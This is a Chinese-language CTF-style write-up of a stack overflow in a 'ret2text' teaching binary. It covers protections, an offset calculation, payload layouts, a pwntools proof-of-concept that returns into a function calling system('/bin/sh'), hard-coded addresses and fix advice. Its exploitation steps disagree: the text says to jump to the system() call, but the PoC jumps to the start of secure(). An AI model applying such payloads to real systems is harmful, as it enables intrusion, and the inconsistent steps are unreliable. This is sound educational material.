# 漏洞分析报告: ret2text

## 基本信息

| 属性 | 值 |
|------|-----|
| 文件名 | ret2text |
| 文件类型 | ELF 32-bit LSB executable, Intel i386 |
| 架构 | i386 (32-bit) |
| 源代码 | 可用 (ret2text.c) |

## 保护机制

| 保护 | 状态 | 影响 |
|------|------|------|
| Stack Canary | ❌ 关闭 | 可直接覆盖返回地址 |
| NX | ✅ 开启 | 栈不可执行, 但可跳转到代码段 |
| PIE | ❌ 关闭 | 地址固定 |
| RELRO | Partial | GOT可写 |

## 漏洞详情

### 漏洞类型
**ret2text** - 返回到代码段中的现有函数

### 源代码分析
```c
void secure(void) {
    int secretcode, input;
    srand(time(NULL));
    secretcode = rand();
    scanf("%d", &input);
    if(input == secretcode)
        system("/bin/sh");  // ← 目标: 执行这个
}

int main(void) {
    char buf[100];
    printf("There is something amazing here...\n");
    gets(buf);              // ← 漏洞点
    printf("Maybe I will tell you next time !");
    return 0;
}
```

### 利用思路
1. `main()` 使用 `gets()` 读取输入, 存在栈溢出
2. `secure()` 函数包含 `system("/bin/sh")`
3. 通过溢出覆盖返回地址, 跳转到 `secure()`
4. 由于 `secure()` 中的条件难以满足, 我们直接跳到调用 `system()` 的位置

### 偏移量计算
```assembly
; main函数反汇编
push   ebp
mov    ebp, esp
sub    esp, 0x6c        ; 分配108字节栈空间
```
- 栈分配: 0x6c = 108 字节
- 偏移量: 0x6c + 4 (saved EBP) = **112 字节**

## 利用方法

### 方法1: ret2text (推荐)
直接跳转到 `secure()` 函数:
```
Payload: [112字节填充][secure地址]
```

### 方法2: ret2libc
调用 `system("/bin/sh")`:
```
Payload: [112字节填充][system@plt][fake_ret][binsh_addr]
```

## PoC代码

```python
from pwn import *

p = process('./ret2text')
p.recvuntil(b'amazing')

# ret2text方法
payload = b'A' * 112 + p32(0x080485fd)
p.sendline(payload)
p.interactive()
```

## 关键地址

| 符号 | 地址 | 说明 |
|------|------|------|
| secure | 0x080485fd | 目标函数 |
| system@plt | 0x08048460 | PLT表项 |
| "/bin/sh" | 0x08048720 | 字符串地址 |

## 修复建议

1. 使用 `fgets()` 替代 `gets()`
2. 启用栈保护: `-fstack-protector-all`
3. 移除或保护 `secure()` 函数

## 难度评级

**初级** - 经典的ret2text入门题
